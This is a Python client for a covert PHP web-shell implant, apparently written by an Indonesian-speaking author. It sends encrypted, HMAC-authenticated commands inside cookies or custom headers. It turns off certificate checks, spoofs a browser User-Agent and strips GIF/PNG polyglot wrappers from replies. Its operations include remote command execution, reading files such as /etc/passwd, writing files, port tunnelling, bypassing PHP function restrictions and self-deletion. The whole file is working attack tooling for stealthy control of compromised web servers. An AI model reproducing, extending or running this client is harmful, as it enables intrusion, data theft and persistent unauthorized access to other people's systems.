#!/usr/bin/env python3
"""Client for the PHP implant v2 (HMAC-counter channel).

    python client.py -u https://host/decept.php -k decept.key probe
    python client.py -u https://host/decept.php -k decept.key exec "id; uname -a"
    python client.py -u https://host/decept.php -k decept.key read /etc/passwd
    python client.py -u https://host/decept.php -k decept.key write /tmp/x.php --data x.php
    python client.py -u https://host/decept.php -k decept.key find /var/www
    python client.py -u https://host/decept.php -k decept.key ssh
    python client.py -u https://host/decept.php -k decept.key port 127.0.0.1:3306
    python client.py -u https://host/decept.php -k decept.key bypass "id" --data bypass.so
    python client.py -u https://host/decept.php -k decept.key destroy

--header mengirim lewat X-P/X-Q (kalau cookie difilter), --gif membuang 15 byte
header GIF dari respons polyglot.
"""
from __future__ import annotations

import argparse
import base64
import gzip
import hashlib
import hmac
import json
import secrets
import ssl
import struct
import time
import urllib.request
from pathlib import Path

GIF_LEN = 15
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
OPS = {"probe": "p", "exec": "e", "read": "r", "write": "w", "ls": "l", "find": "f",
       "bypass": "b", "port": "t", "ssh": "s", "touch": "y", "destroy": "z",
       "ffi": "i", "hash": "h", "append": "a", "stage": "p"}


def keystream(key: bytes, nonce: bytes, n: int) -> bytes:
    out = b""
    ctr = 0
    while len(out) < n:
        out += hmac.new(key, nonce + struct.pack(">I", ctr), hashlib.sha256).digest()
        ctr += 1
    return out[:n]


def crypt(data: bytes, nonce: bytes, key: bytes) -> bytes:
    ks = keystream(key, nonce, len(data))
    return bytes(a ^ b for a, b in zip(data, ks))


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def encode(key: bytes, op: str, arg: str = "", data: bytes = b"", gz: bool = False,
           shutdown: bool = False, enc: bool = False) -> tuple[str, str]:
    body: dict = {"t": int(time.time()), "o": op, "c": arg}
    if data:
        body["d"] = base64.b64encode(data).decode()
    if gz:
        body["g"] = 1
    if shutdown:
        body["q"] = 1
    if enc:
        body["x"] = 1
    plain = json.dumps(body, separators=(",", ":")).encode()
    nonce = secrets.token_bytes(8)
    ct = crypt(plain, nonce, key)
    tag = hmac.new(key, nonce + ct, hashlib.sha256).digest()[:16]
    return b64u(nonce + ct), b64u(tag)


def send(url: str, key: bytes, op: str, arg: str = "", data: bytes = b"",
         header: bool = False, gif: bool = False, gz: bool = False, shutdown: bool = False,
         enc: bool = False, bust: bool = True, timeout: int = 30) -> bytes:
    p, q = encode(key, op, arg, data, gz, shutdown, enc)
    hdrs = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36", "Accept": "*/*"}
    if header:
        hdrs["X-P"], hdrs["X-Q"] = p, q
    else:
        hdrs["Cookie"] = f"_p={p}; _q={q}"
    if gz:
        hdrs["Accept-Encoding"] = "gzip"
    if bust:
        url += ("&" if "?" in url else "?") + "_r=" + secrets.token_hex(4)
    req = urllib.request.Request(url, headers=hdrs)
    with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
        out = r.read()
        if r.headers.get("Content-Encoding") == "gzip":
            out = gzip.decompress(out)
    if gif and out.startswith(b"GIF89a"):
        out = out[GIF_LEN:]
    if out.startswith(b"\x89PNG"):
        end = out.find(b"IEND")
        if end != -1:
            out = out[end + 8:]
    if enc:
        raw = base64.b64decode(out)
        out = crypt(raw[8:], raw[:8], key)
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("-k", "--key", required=True)
    ap.add_argument("--header", action="store_true")
    ap.add_argument("--gif", action="store_true")
    ap.add_argument("--gzip", action="store_true")
    ap.add_argument("--data", default="", help="file biner untuk write/bypass")
    ap.add_argument("--range", default="", help="offset:length untuk read")
    ap.add_argument("--shutdown", action="store_true", help="hapus shell setelah respons")
    ap.add_argument("--enc", action="store_true", help="respons dienkripsi")
    ap.add_argument("--no-bust", action="store_true", help="jangan tambah cache-buster")
    ap.add_argument("op", choices=list(OPS))
    ap.add_argument("arg", nargs="?", default="")
    args = ap.parse_args()
    key_path = Path(args.key)
    key = bytes.fromhex(key_path.read_text().strip() if key_path.exists() else args.key)
    data = Path(args.data).read_bytes() if args.data else b""
    if args.range:
        data = args.range.encode()
    out = send(args.url, key, OPS[args.op], args.arg, data,
               header=args.header, gif=args.gif, gz=args.gzip, shutdown=args.shutdown,
               enc=args.enc, bust=not args.no_bust)
    try:
        print(out.decode("utf-8"))
    except UnicodeDecodeError:
        print(repr(out))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
